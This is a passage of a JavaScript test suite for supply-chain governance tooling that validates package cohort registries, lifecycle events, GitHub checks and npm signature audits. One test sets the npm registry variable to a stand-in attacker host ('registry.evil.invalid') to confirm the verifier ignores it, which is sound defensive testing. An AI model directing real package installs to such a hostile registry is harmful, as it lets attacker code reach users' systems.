  const cooldownFree = registry(["PUBLISHED_UNQUALIFIED", "VERIFIED", "QUALIFIED"]);
  const withdrawn = structuredClone(cooldownFree);
  const withdrawal = {
    sequence: withdrawn.events.length + 1,
    cohort_id: withdrawn.cohorts[0].cohort_id,
    state: "WITHDRAWN",
    effective_at: "2026-08-18T03:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/docs-cohorts/withdrawal.json"],
    canary_evidence: [],
    previous_event_digest: withdrawn.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  withdrawal.event_digest = cohortEventDigest(withdrawal);
  withdrawn.events.push(withdrawal);
  assert.equal(
    validateEmergencyCohortAppend(cooldownFree, withdrawn, Date.parse("2026-08-18T03:00:00Z")),
    1,
  );
});

test("rejects malformed or backdated dependency-free emergency events", () => {
  const previous = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const mutateAndValidate = (mutate) => {
    const current = structuredClone(previous);
    const event = {
      sequence: current.events.length + 1,
      cohort_id: current.cohorts[0].cohort_id,
      state: "SUSPENDED",
      effective_at: "2026-08-18T03:00:00Z",
      support_until: null,
      evidence_references: ["governance/evidence/docs-cohorts/emergency.json"],
      canary_evidence: [],
      previous_event_digest: current.events.at(-1).event_digest,
      event_digest: `sha256:${"0".repeat(64)}`,
    };
    mutate(event);
    event.event_digest = cohortEventDigest(event);
    current.events.push(event);
    return () =>
      validateEmergencyCohortAppend(previous, current, Date.parse("2026-08-18T03:00:00Z"));
  };
  for (const mutation of [
    (event) => {
      event.effective_at = "2026-08-17T23:59:59Z";
    },
    (event) => {
      event.evidence_references = ["x", "x"];
    },
    (event) => {
      event.evidence_references = ["x".repeat(2049)];
    },
    (event) => {
      event.support_until = "2026-08-19T00:00:00Z";
    },
    (event) => {
      event.canary_evidence = [{}];
    },
  ]) {
    assert.throws(mutateAndValidate(mutation));
  }
});

test("rejects authority changes, deletes, and both sides of lifecycle renames", () => {
  assert.doesNotThrow(() =>
    validateCohortLifecycleChangedFiles([
      { filename: "governance/docs-qualified-cohorts.json", status: "modified" },
      { filename: "governance/evidence/docs-cohorts/suspend-1.json", status: "added" },
    ]),
  );
  for (const files of [
    [{ filename: "package.json", status: "modified" }],
    [{ filename: "scripts/verify-docs-cohort-evidence.mjs", status: "modified" }],
    [{ filename: "governance/docs-qualified-cohorts.json", status: "removed" }],
    [
      {
        filename: "governance/evidence/docs-cohorts/new.json",
        previous_filename: "scripts/validator.mjs",
        status: "renamed",
      },
    ],
  ]) {
    assert.throws(
      () => validateCohortLifecycleChangedFiles(files),
      /forbidden authority|cannot be renamed|newly added inert/u,
    );
  }
});

test("rejects mutation, deletion, digest drift, and invalid lifecycle transitions", () => {
  const previous = registry();
  const changed = structuredClone(previous);
  changed.cohorts[0].assets.skill.digest = `sha256:${"9".repeat(64)}`;
  assert.throws(() => assertDocsCohortAppendOnly(previous, changed), /immutable/u);
  assert.throws(
    () => validateDocsQualifiedCohorts(changed, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
    /record digest/u,
  );
  const invalid = registry(["PUBLISHED_UNQUALIFIED", "QUALIFIED"]);
  assert.throws(
    () => validateDocsQualifiedCohorts(invalid, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
    /transition/u,
  );
  const skippedCanary = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "RECOMMENDED",
  ]);
  assert.throws(
    () =>
      validateDocsQualifiedCohorts(skippedCanary, registrySchema, { asOf: "2026-08-18T02:00:00Z" }),
    /transition/u,
  );
});

test("projects the exact central record and lifecycle event into consumer shape", () => {
  const recommended = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const projection = qualifiedCohortProjection(recommended, recommended.cohorts[0].cohort_id, {
    asOf: "2026-08-18T02:00:00Z",
  });
  assert.equal(projection.recordDigest, recommended.cohorts[0].record_digest);
  assert.equal(
    projection.qualificationEventDigest,
    recommended.events.find(({ state }) => state === "QUALIFIED").event_digest,
  );
  assert.equal("lifecycleState" in projection, false);
  assert.equal(projection.canaryRepositoryIds, undefined);
  assert.equal(
    projection.assets.callerWorkflowDigest,
    recommended.cohorts[0].assets.caller_workflow.rendered_digest,
  );
});

test("keeps consumer projection byte-identical across mutable lifecycle events", () => {
  const recommended = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const suspended = structuredClone(recommended);
  const event = {
    sequence: suspended.events.length + 1,
    cohort_id: suspended.cohorts[0].cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-18T03:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/suspension.json"],
    canary_evidence: [],
    previous_event_digest: suspended.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  suspended.events.push(event);
  assert.deepEqual(
    qualifiedCohortProjection(recommended, recommended.cohorts[0].cohort_id, {
      asOf: "2026-08-18T02:00:00Z",
    }),
    qualifiedCohortProjection(suspended, suspended.cohorts[0].cohort_id, {
      asOf: "2026-08-18T03:00:00Z",
    }),
  );
});

test("requires exact canary evidence and never falls back after suspension", () => {
  const recommended = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const badCanary = structuredClone(recommended);
  badCanary.events.find(({ state }) => state === "CANARY").canary_evidence[0].repository_id = 999;
  const canary = badCanary.events.find(({ state }) => state === "CANARY");
  canary.event_digest = cohortEventDigest(canary);
  const recommendedEvent = badCanary.events.at(-1);
  recommendedEvent.previous_event_digest = canary.event_digest;
  recommendedEvent.event_digest = cohortEventDigest(recommendedEvent);
  assert.throws(
    () => validateDocsQualifiedCohorts(badCanary, registrySchema, { asOf: "2026-08-18T02:00:00Z" }),
    /exact declared canary set/u,
  );

  const suspended = structuredClone(recommended);
  const event = {
    sequence: suspended.events.length + 1,
    cohort_id: suspended.cohorts[0].cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-18T03:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/suspension.json"],
    canary_evidence: [],
    previous_event_digest: suspended.events.at(-1).event_digest,
    event_digest: `sha256:${"1".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  suspended.events.push(event);
  assert.equal(recommendedDocsCohort(suspended, { asOf: "2026-08-18T03:00:00Z" }), undefined);
});

test("treats eligible_after as informational and rejects future-dated lifecycle evidence", () => {
  const tooYoung = registry();
  tooYoung.cohorts[0].eligible_after = "2026-08-16T12:00:00Z";
  tooYoung.cohorts[0].record_digest = cohortRecordDigest(tooYoung.cohorts[0]);
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(tooYoung, registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
  );
  assert.throws(
    () =>
      validateDocsQualifiedCohorts(registry(), registrySchema, { asOf: "2026-08-17T23:59:59Z" }),
    /future/u,
  );
});

test("validates expiring enumerable exceptions at a declared date", () => {
  const boundary = { ...structuredClone(exceptions), exceptions: [activeException()] };
  assert.doesNotThrow(() =>
    validateDocsProtocolExceptions(structuredClone(boundary), exceptionsSchema, {
      asOf: "2026-09-16",
    }),
  );
  assert.throws(
    () =>
      validateDocsProtocolExceptions(structuredClone(boundary), exceptionsSchema, {
        asOf: "2026-11-17",
      }),
    /expired/u,
  );
  assert.throws(
    () =>
      validateDocsProtocolExceptions(structuredClone(boundary), exceptionsSchema, {
        asOf: "2026-09-17",
      }),
    /review is due/u,
  );
});

test("retired Docs exceptions require coherent references and retain active authority checks", () => {
  const policy = structuredClone(docsPolicy);
  const platform = policy.repositories.find(({ repository_id: id }) => id === 1319378484);
  platform.required_check_exception_id = null;
  const retired = { ...structuredClone(exceptions), exceptions: [] };
  const anchor =
    Math.ceil(
      Math.max(...authoritativeRegistry.events.map(({ effective_at: at }) => Date.parse(at))) /
        1000,
    ) * 1000;
  const asOf = new Date(anchor).toISOString().replace(".000Z", "Z");
  const day = (offset) => new Date(anchor + offset * 86_400_000).toISOString().slice(0, 10);
  const validateReferences = (candidate, security = securityPolicy) =>
    validateDocsGovernanceReferences(authoritativeRegistry, candidate, policy, security, { asOf });
  assert.doesNotThrow(() =>
    validateDocsProtocolExceptions(retired, exceptionsSchema, { asOf: day(0) }),
  );
  assert.doesNotThrow(() => validateReferences(retired));

  const active = {
    ...retired,
    exceptions: [
      { ...activeException(), last_reviewed_at: day(0), review_after: day(1), expires_at: day(2) },
    ],
  };
  assert.doesNotThrow(() =>
    validateDocsProtocolExceptions(active, exceptionsSchema, { asOf: day(0) }),
  );
  assert.throws(
    () => validateReferences(active),
    /Every Docs Protocol exception must be referenced/u,
  );
  platform.required_check_exception_id = active.exceptions[0].id;
  assert.throws(
    () => validateReferences(retired),
    /references an unknown Docs Protocol exception/u,
  );
  assert.doesNotThrow(() => validateReferences(active));

  const wrongOwner = structuredClone(active);
  wrongOwner.exceptions[0].repository_id += 1;
  assert.throws(() => validateReferences(wrongOwner), /exception repository ID does not match/u);
  const missingSecurity = structuredClone(securityPolicy);
  missingSecurity.required_check_exceptions = [];
  assert.throws(
    () => validateReferences(active, missingSecurity),
    /does not bind central security authority/u,
  );
  const duplicate = structuredClone(active);
  duplicate.exceptions.push(structuredClone(duplicate.exceptions[0]));
  assert.throws(
    () => validateDocsProtocolExceptions(duplicate, exceptionsSchema, { asOf: day(0) }),
    /exception IDs must be unique/u,
  );
  const malformed = structuredClone(active);
  malformed.exceptions[0].status = "retired";
  assert.throws(
    () => validateDocsProtocolExceptions(malformed, exceptionsSchema, { asOf: day(0) }),
    /JSON Schema/u,
  );
});

test("collects 101+ repositories without truncating at the first API page", async () => {
  const source = Array.from({ length: 205 }, (_value, index) => ({ id: index + 1 }));
  const observedPages = [];
  const result = await collectRepositoryInventoryPages(({ page, perPage }) => {
    observedPages.push(page);
    const start = (page - 1) * perPage;
    return Promise.resolve(source.slice(start, start + perPage));
  });
  assert.deepEqual(result, source);
  assert.deepEqual(observedPages, [1, 2, 3, 4]);
  await assert.rejects(
    collectRepositoryInventoryPages(({ page }) =>
      Promise.resolve(page === 1 ? [{ id: 1 }] : page === 2 ? [{ id: 1 }] : []),
    ),
    /repeats/u,
  );
});

test("rejects inventory drift across complete paginated observations", async () => {
  let pass = 0;
  await assert.rejects(
    observeStableRepositoryInventory(({ page }) => {
      if (page === 1) {
        pass += 1;
      }
      if (page > 1) {
        return Promise.resolve([]);
      }
      return Promise.resolve([{ id: pass === 1 ? 1 : 2 }]);
    }),
    /changed during observation/u,
  );
});

test("resolves fork parent from individual repository metadata, not the org list", async () => {
  const repositories = await resolveForkParents(
    [
      {
        id: 42,
        full_name: "agent-teams-ai/craig-meeting-gateway",
        fork: true,
      },
    ],
    async () => ({
      id: 42,
      full_name: "agent-teams-ai/craig-meeting-gateway",
      fork: true,
      parent: { full_name: "CraigChat/craig" },
    }),
  );
  assert.equal(repositories[0].fork_parent, "CraigChat/craig");
  await assert.rejects(
    resolveForkParents(
      [
        {
          id: 42,
          full_name: "agent-teams-ai/craig-meeting-gateway",
          fork: true,
        },
      ],
      async () => ({ id: 42, full_name: "agent-teams-ai/craig-meeting-gateway", fork: true }),
    ),
    /fork metadata is incomplete/u,
  );
});

test("accepts the exact protected default-branch head without an identical compare call", async () => {
  const head = "a".repeat(40);
  const calls = [];
  const result = await defaultIsDefaultBranchAncestor(
    "agent-teams-ai/engineering-foundation",
    "main",
    head,
    async (program, args) => {
      calls.push([program, args]);
      assert.equal(program, "gh");
      assert.match(args[1], /\/branches\/main$/u);
      return { stdout: `${head}\n`, stderr: "" };
    },
  );
  assert.equal(result, true);
  assert.equal(calls.length, 1);
});

test("proves ancestry from commit history when GitHub compare returns 404", async () => {
  const head = "a".repeat(40);
  const revision = "b".repeat(40);
  const calls = [];
  const result = await defaultIsDefaultBranchAncestor(
    "agent-teams-ai/.github",
    "main",
    revision,
    async (program, args) => {
      calls.push([program, args]);
      assert.equal(program, "gh");
      if (calls.length === 1) {
        return { stdout: `${head}\n`, stderr: "" };
      }
      if (calls.length === 2) {
        const error = new Error("GitHub compare failed");
        error.stderr = "gh: Not Found (HTTP 404)\n";
        throw error;
      }
      assert.match(args[1], /\/commits\?sha=a{40}&per_page=100&page=1$/u);
      return { stdout: `${head}\n${revision}\n`, stderr: "" };
    },
  );
  assert.equal(result, true);
  assert.equal(calls.length, 3);
});

test("does not hide non-404 GitHub compare failures", async () => {
  const head = "a".repeat(40);
  const expected = new Error("GitHub compare unavailable");
  expected.stderr = "gh: Service Unavailable (HTTP 503)\n";
  await assert.rejects(
    defaultIsDefaultBranchAncestor(
      "agent-teams-ai/.github",
      "main",
      "b".repeat(40),
      async (_program, args) => {
        if (args[1].includes("/branches/")) {
          return { stdout: `${head}\n`, stderr: "" };
        }
        throw expected;
      },
    ),
    (error) => error === expected,
  );
});

test("installs exact packages before npm cryptographic signature audit", async () => {
  const calls = [];
  const priorRegistry = process.env.NPM_CONFIG_REGISTRY;
  process.env.NPM_CONFIG_REGISTRY = "https://registry.evil.invalid/";
  try {
    await verifyInstalledPackageSignatures(cohort().packages, async (program, args, options) => {
      calls.push([program, args, options]);
      assert.equal(options.env.NPM_CONFIG_REGISTRY, undefined);
      assert.match(options.env.NPM_CONFIG_USERCONFIG, /\/user\.npmrc$/u);
      assert.match(options.env.NPM_CONFIG_GLOBALCONFIG, /\/global\.npmrc$/u);
      assert.notEqual(options.env.NPM_CONFIG_USERCONFIG, options.env.NPM_CONFIG_GLOBALCONFIG);
      assert.equal(await readFile(options.env.NPM_CONFIG_USERCONFIG, "utf8"), "");
      assert.equal(await readFile(options.env.NPM_CONFIG_GLOBALCONFIG, "utf8"), "");
      assert.ok(args.includes("--registry=https://registry.npmjs.org/"));
      return {
        stdout:
          args[0] === "audit"
            ? JSON.stringify({
                invalid: [],
                missing: [],
                verified: [
                  ...cohort().packages.map(({ name, version }) => ({ name, version })),
                  { name: "yaml", version: "2.9.0", attestationBundles: [] },
                ],
              })
            : "",
        stderr: "",
      };
    });
  } finally {
    if (priorRegistry === undefined) {
      delete process.env.NPM_CONFIG_REGISTRY;
    } else {
      process.env.NPM_CONFIG_REGISTRY = priorRegistry;
    }
  }
  assert.equal(calls.length, 2);
  assert.deepEqual(
    calls.map(([, args]) => args.slice(0, 2)),
    [
      ["install", "--ignore-scripts"],
      ["audit", "signatures"],
    ],
  );
  assert.ok(calls[1][1].includes("--json"));
  assert.ok(calls[1][1].includes("--include-attestations"));
  assert.equal(calls[0][1].includes("--package-lock-only"), false);
});

test("derives the qualified runtime closure with the fixed isolated pnpm resolver", async () => {
  const calls = [];
  let runtimeRoot;
  const observed = await resolvePublishedRuntimeClosure(
    cohort().packages,
    async (program, args, options) => {
      calls.push([program, args, options]);
      assert.equal(program, "/trusted/pnpm-v1");
      assert.match(options.cwd, /docs-cohort-runtime-closure-/u);
      assert.equal(await readFile(options.env.NPM_CONFIG_USERCONFIG, "utf8"), "");
      assert.equal(await readFile(options.env.NPM_CONFIG_GLOBALCONFIG, "utf8"), "");
      if (args[0] === "--version") {
        runtimeRoot = options.cwd;
        await assert.rejects(readFile(join(options.cwd, "package.json")), { code: "ENOENT" });
        return { stdout: "11.18.0\n", stderr: "" };
      }
      const root = args[args.indexOf("--dir") + 1];
      assert.equal(options.cwd, runtimeRoot);
      assert.equal(
        JSON.parse(await readFile(join(root, "package.json"), "utf8")).packageManager,
        "pnpm@11.18.0",
      );
      await writeFile(join(root, "pnpm-lock.yaml"), YAML.stringify(runtimeLock()));
      return { stdout: "", stderr: "" };
    },
    { pnpmBinary: "/trusted/pnpm-v1" },
  );
  assert.deepEqual(observed, runtimeClosureEvidence());
  assert.equal(calls.length, 2);
  assert.deepEqual(calls[0][1], ["--version"]);
  assert.ok(calls[1][1].includes("--lockfile-only"));
  assert.ok(calls[1][1].includes("--ignore-scripts"));
  assert.ok(calls[1][1].includes("--ignore-pnpmfile"));
  assert.ok(calls[1][1].includes("--ignore-workspace"));
  assert.match(calls[0][2].env.NPM_CONFIG_USERCONFIG, /\/user\.npmrc$/u);
  assert.match(calls[0][2].env.NPM_CONFIG_GLOBALCONFIG, /\/global\.npmrc$/u);
  assert.notEqual(calls[0][2].env.NPM_CONFIG_USERCONFIG, calls[0][2].env.NPM_CONFIG_GLOBALCONFIG);
});

function verifierAdapters(record, overrides = {}) {
  const integrityHex = Buffer.from(INTEGRITY.slice("sha512-".length), "base64").toString("hex");
  const attestationFor = (entry) => {
    const statement = {
      subject: [{ name: `${entry.name}@${entry.version}`, digest: { sha512: integrityHex } }],
      predicate: {
        buildDefinition: {
          externalParameters: {
            workflow: {
              repository: "https://github.com/agent-teams-ai/engineering-foundation",
              path: entry.provenance.source_workflow,
            },
          },
          resolvedDependencies: [{ digest: { gitCommit: entry.provenance.source_commit } }],
        },
        runDetails: {
          metadata: { invocationId: `${entry.provenance.workflow_run_url}/attempts/1` },
        },
      },
    };
    return {
      predicateType: "https://slsa.dev/provenance/v1",
      bundle: {
        dsseEnvelope: { payload: Buffer.from(JSON.stringify(statement)).toString("base64") },
      },
    };
  };
  return {
    asOf: "2026-08-18T02:00:00Z",
    npmView: async (specifier) => {
      const entry = record.packages.find(({ name, version }) => specifier === `${name}@${version}`);
      return {
        dist: {
          integrity: entry.integrity,
          attestations: { url: entry.provenance.registry_attestation_url },
        },
      };
    },
    npmTimes: async (name) =>
      Object.fromEntries(
        record.packages
          .filter((entry) => entry.name === name)
          .map((entry) => [entry.version, entry.published_at]),
      ),
    fetchJson: async (url) => {
      const entry = record.packages.find(
        ({ provenance }) => provenance.registry_attestation_url === url,
      );
      return { attestations: [attestationFor(entry)] };
    },
    verifySignatures: async () =>
      record.packages.map((entry) => ({
        name: entry.name,
        version: entry.version,
        registry: "https://registry.npmjs.org/",
        attestations: { url: entry.provenance.registry_attestation_url },
        attestationBundles: [attestationFor(entry)],
      })),
    resolveRuntimeClosure: async () => runtimeClosureEvidence(),
    readRuntimeClosureEvidence: async () => runtimeClosureEvidence().source,
    readPublishedPackage: async (_entry, paths) =>
      new Map(
        paths.map((path) => [
          path,
          Buffer.from(
            path === "package.json"
              ? JSON.stringify({
                  dependencies: {
                    "@agent-teams/engineering-foundation": record.packages[0].version,
                  },
                })
              : ASSET_CONTENTS[path],
          ),
        ]),
      ),
    getWorkflowBlob: async () => record.reusable_workflow.blob_sha,
    getWorkflowSource: async () => qualifiedWorkflowSource,
    getRepository: async (repository) => ({
      id:
        repository === "agent-teams-ai/agent-runtime"
          ? 1314129620
          : repository === "agent-teams-ai/engineering-foundation"
            ? 1316243988
            : 1316243981,
      full_name: repository,
      default_branch: "main",
    }),
    getDefaultBranch: async () => ({ protected: true, commit: { sha: "1".repeat(40) } }),
    isDefaultBranchAncestor: async () => true,
    getCheckRuns: async () => [
      {
        id: 456,
        head_sha: "7".repeat(40),
        name: "docs-protocol / docs-protocol-check",
        app: { id: 15368 },
        conclusion: "success",
        html_url: "https://github.com/agent-teams-ai/agent-runtime/actions/runs/123/job/456",
      },
    ],
    getWorkflowRun: async (repository, _runId, attempt) =>
      repository === "agent-teams-ai/engineering-foundation"
        ? {
            id: 123,
            run_attempt: attempt,
            head_sha: "1".repeat(40),
            head_branch: "main",
            event: "push",
            status: "completed",
            conclusion:
              record.packages[0].provenance.reconciliation === undefined || attempt > 1
                ? "success"
                : "failure",
            path: ".github/workflows/release.yml",
            html_url: "https://github.com/agent-teams-ai/engineering-foundation/actions/runs/123",
            repository: { id: 1316243988, full_name: repository },
          }
        : {
            id: 123,
            head_sha: "7".repeat(40),
            head_branch: "main",
            event: "push",
            conclusion: "success",
            workflow_id: 789,
            path: ".github/workflows/docs-protocol.yml",
            repository: { id: 1314129620, full_name: "agent-teams-ai/agent-runtime" },
          },
    getWorkflowAttemptJobs: async (_repository, _runId, attempt) => [
      {
        id: attempt === 1 ? 700 : 777,
        name: "release",
        run_attempt: attempt,
        head_sha: "1".repeat(40),
        status: "completed",
        conclusion: attempt === 1 ? "failure" : "success",
        html_url: `https://github.com/agent-teams-ai/engineering-foundation/actions/runs/123/job/${
          attempt === 1 ? 700 : 777
        }`,
      },
    ],
    getLatestWorkflowRun: async (repository) => ({
      id: 123,
      head_sha: "7".repeat(40),
      head_branch: "main",
      event: "push",
      conclusion: "success",
      workflow_id: 789,
      path: ".github/workflows/docs-protocol.yml",
      repository: { id: 1314129620, full_name: repository },
    }),
    readRepositoryFile: async () =>
      Buffer.from(
        "uses: agent-teams-ai/.github/.github/workflows/docs-protocol-check.yml@" +
          "2".repeat(40) +
          "\n",
      ),
    ...overrides,
  };
}

function cohortV2EvidenceFixture(generation = 2) {
  const previous = generation === 3 ? cohortV2EvidenceFixture().registry : registry();
  if (generation === 3) {
    for (const [state, hour] of [
      ["VERIFIED", "01"],
      ["QUALIFIED", "02"],
    ]) {
      const event = {
        ...structuredClone(previous.events.at(-1)),
        sequence: previous.events.length + 1,
        state,
        effective_at: `2026-08-19T${hour}:00:00Z`,
        previous_event_digest: previous.events.at(-1).event_digest,
      };
      event.event_digest = cohortEventDigest(event);
      previous.events.push(event);
    }
  }
  const result = structuredClone(previous);
  const predecessor = result.cohorts.at(-1);
  const version = "1.0.0-rc.1";
  const versions = {
    "@agent-teams/repository-mutation": "0.4.2",
    "@agent-teams/document-authoring": "0.3.6",
    "@agent-teams/docs-protocol": "0.6.6",
    "@agent-teams/docs-protocol-agent-teams": "0.5.5",
    "@agent-teams/engineering-foundation": "3.0.0",
  };
  const versionFor = (name) => (generation === 3 ? versions[name] : version);
  const packages = DOCS_COHORT_V2_PACKAGES.map(({ name, role }) => ({
    name,
    role,
    version: versionFor(name),
    integrity: INTEGRITY,
    registry: "https://registry.npmjs.org/",
    published_at: "2026-08-19T00:00:00Z",
    provenance: {
      source_repository: "agent-teams-ai/engineering-foundation",
      source_repository_id: 1316243988,
      source_workflow: ".github/workflows/release.yml",
      source_commit: "1".repeat(40),
      workflow_run_id: 123,
      workflow_run_attempt: 1,
      registry_attestation_url: `https://registry.npmjs.org/-/npm/v1/attestations/${name.replace(
        "/",
        "%2f",
      )}@${versionFor(name)}`,
      workflow_run_url: "https://github.com/agent-teams-ai/engineering-foundation/actions/runs/123",
      signature_verified: true,
    },
  }));
  const locator = (name) => `${name}@${versionFor(name)}`;
  const dependencyMap = (from) =>
    Object.fromEntries(
      DOCS_COHORT_V2_DEPENDENCY_EDGES.filter((edge) => edge.from === from).map(({ to }) => [
        to,
        versionFor(to),
      ]),
    );
  const lock = {
    lockfileVersion: "9.0",
    importers: {
      ".": {
        devDependencies: Object.fromEntries(
          packages
            .filter(({ role }) => role === "direct")
            .map(({ name }) => [name, { specifier: versionFor(name), version: versionFor(name) }]),
        ),
      },
    },
    packages: Object.fromEntries(
      packages.map(({ name }) => [locator(name), { resolution: { integrity: INTEGRITY } }]),
    ),
    snapshots: Object.fromEntries(
      packages.map(({ name }) => [locator(name), { dependencies: dependencyMap(name) }]),
    ),
  };
  const closure = docsRuntimeClosureV2Evidence(lock, packages);
  const bundle = {
    cohort: qualifiedCohortProjection(previous, predecessor.cohort_id, {
      asOf: "2026-08-20T00:00:00Z",
    }),
    skillPath: `assets/history/${predecessor.assets.skill.digest.replace(":", "-")}/skill.md`,
    skillDigest: predecessor.assets.skill.digest,
    callerWorkflowPath: `assets/history/${predecessor.assets.caller_workflow.rendered_digest.replace(
      ":",
      "-",
    )}/caller.yml`,
    callerWorkflowDigest: predecessor.assets.caller_workflow.rendered_digest,
    ...canonicalDocsManagedAssetDigests({
      profilePath: QUALIFIED_DOCS_PROFILE_PATH,
      skillPath: QUALIFIED_DOCS_SKILL_PATH,
    }),
  };
  const transitionBytes = Buffer.from(
    `${JSON.stringify({
      currentSourceExecutors: [],
      directTargetBundles: [bundle],
      schemaVersion: 1,
    })}\n`,
  );
  const contents = {
    ...ASSET_CONTENTS,
    "assets/transition-catalog.json": transitionBytes,
  };
  const digest = (path) => `sha256:${createHash("sha256").update(contents[path]).digest("hex")}`;
  const record = {
    cohort_generation: generation,
    cohort_id: `docs-2026-08-20-v${generation}-rc1`,
    channel: "rc",
    packages,
    dependency_edges: DOCS_COHORT_V2_DEPENDENCY_EDGES,
    reusable_workflow: structuredClone(predecessor.reusable_workflow),
    schemas: {
      consumer_integration: 3,
      managed_state: 2,
      docs_protocol: 1,
      qualification_receipt: 3,
      foundation_plan: 1,
      foundation_journal: 1,
      foundation_receipt: 1,
      foundation_envelope: 5,
    },
    assets: {
      skill: {
        package: "@agent-teams/docs-protocol-agent-teams",
        path: "skills/docs/SKILL.md",
        digest: digest("skills/docs/SKILL.md"),
      },
      caller_workflow: {
        package: "@agent-teams/docs-protocol-agent-teams",
        path: "assets/docs-protocol.yml",
        digest: digest("assets/docs-protocol.yml"),
        rendered_digest: renderedCallerDigest(),
      },
      asset_catalog: {
        package: "@agent-teams/docs-protocol-agent-teams",
        path: "assets/catalog.json",
        digest: digest("assets/catalog.json"),
      },
      transition_catalog: {
        package: "@agent-teams/docs-protocol-agent-teams",
        path: "assets/transition-catalog.json",
        digest: digest("assets/transition-catalog.json"),
      },
    },
    runtime: structuredClone(predecessor.runtime),
    runtime_closure: closure.authority,
    eligible_after: "2026-08-20T00:00:00Z",
    upgrade_from: [predecessor.cohort_id],
    rollback_to: [predecessor.cohort_id],
    canary_repositories: structuredClone(predecessor.canary_repositories),
    evidence_references: ["governance/evidence/docs-cohorts/v2.json"],
    record_digest: `sha256:${"0".repeat(64)}`,
  };
  if (generation === 3) {
    record.schemas = {
      ...record.schemas,
      consumer_integration: 4,
      managed_state: 3,
      qualification_receipt: 1,
    };
    record.candidate_digest = `sha256:${"a".repeat(64)}`;
    record.policy_identity = {
      id: "agent-teams.docs-protocol-current-policy",
      version: "3.0.0",
      digest: `sha256:${"b".repeat(64)}`,
    };
    const runtime = DOCS_COHORT_V3_CURRENT_RUNTIME;
    record.runtime = {
      selected_lane: runtime.selectedLane,
      node: runtime.node,
      pnpm: runtime.pnpm,
      qualification_runtime: {
        node_version: runtime.qualificationRuntime.nodeVersion,
        pnpm_version: runtime.qualificationRuntime.pnpmVersion,
        platform: runtime.qualificationRuntime.platform,
        architecture: runtime.qualificationRuntime.architecture,
      },
    };
  }
  record.record_digest = cohortRecordDigest(record);
  result.cohorts.push(record);
  const event = {
    sequence: result.events.length + 1,
    cohort_id: record.cohort_id,
    state: "PUBLISHED_UNQUALIFIED",
    effective_at: "2026-08-19T00:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/docs-cohorts/v2-published.json"],
    canary_evidence: [],
    previous_event_digest: result.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  result.events.push(event);
  const historical = {
    [bundle.skillPath]: Buffer.from(ASSET_CONTENTS["skills/docs/SKILL.md"]),
    [bundle.callerWorkflowPath]: Buffer.from(
      "uses: agent-teams-ai/.github/.github/workflows/docs-protocol-check.yml@" +
        "2".repeat(40) +
        "\n",
    ),
  };
  const adapters = verifierAdapters(record, {
    asOf: "2026-08-20T00:00:00Z",
    resolveRuntimeClosure: async (_packages, options) => {
      assert.deepEqual(options, {
        cohortGeneration: generation,
        ...(generation === 3 ? { selectedPolicyIdentity: record.policy_identity } : {}),
      });
      return closure;
    },
    readRuntimeClosureEvidence: async () => closure.source,
    readPublishedPackage: async (entry, paths) => {
      assert.ok(
        entry.name === "@agent-teams/docs-protocol-agent-teams" ||
          (paths.length === 1 && paths[0] === "package.json"),
      );
      return new Map(
        paths.map((path) => {
          const value =
            path === "package.json"
              ? JSON.stringify({ dependencies: dependencyMap(entry.name) })
              : (contents[path] ?? historical[path]);
          assert.notEqual(value, undefined, `Missing v2 published fixture ${path}`);
          return [path, Buffer.isBuffer(value) ? value : Buffer.from(value)];
        }),
      );
    },
  });
  return { adapters, closure, lock, previous, record, registry: result };
}

test("v2 runtime resolver uses pnpm 11.20 with exactly three explicit roots", async () => {
  const fixture = cohortV2EvidenceFixture();
  let manifest;
  let runtimeRoot;
  const observed = await resolvePublishedRuntimeClosure(
    fixture.record.packages,
    async (program, args, options) => {
      assert.equal(program, "/trusted/pnpm-v2");
      assert.match(options.cwd, /docs-cohort-runtime-closure-/u);
      if (args[0] === "--version") {
        runtimeRoot = options.cwd;
        await assert.rejects(readFile(join(options.cwd, "package.json")), { code: "ENOENT" });
        return { stdout: "11.20.0\n", stderr: "" };
      }
      const root = args[args.indexOf("--dir") + 1];
      assert.equal(options.cwd, runtimeRoot);
      manifest = JSON.parse(await readFile(join(root, "package.json"), "utf8"));
      await writeFile(join(root, "pnpm-lock.yaml"), YAML.stringify(fixture.lock));
      return { stdout: "", stderr: "" };
    },
    { cohortGeneration: 2, pnpmBinary: "/trusted/pnpm-v2" },
  );
  assert.equal(manifest.packageManager, "pnpm@11.20.0");
  assert.deepEqual(
    Object.keys(manifest.devDependencies).sort(),
    DOCS_COHORT_V2_PACKAGES.filter(({ role }) => role === "direct")
      .map(({ name }) => name)
      .sort(),
  );
  assert.deepEqual(observed, fixture.closure);
});

test("runtime resolver rejects PATH lookup, non-absolute binaries, and mixed pnpm versions", async () => {
  const candidate = cohort().packages;
  await assert.rejects(
    resolvePublishedRuntimeClosure(candidate, async () => ({
      stdout: "11.18.0\n",
      stderr: "",
    })),
    /trusted absolute pnpm binary path/u,
  );
  await assert.rejects(
    resolvePublishedRuntimeClosure(
      candidate,
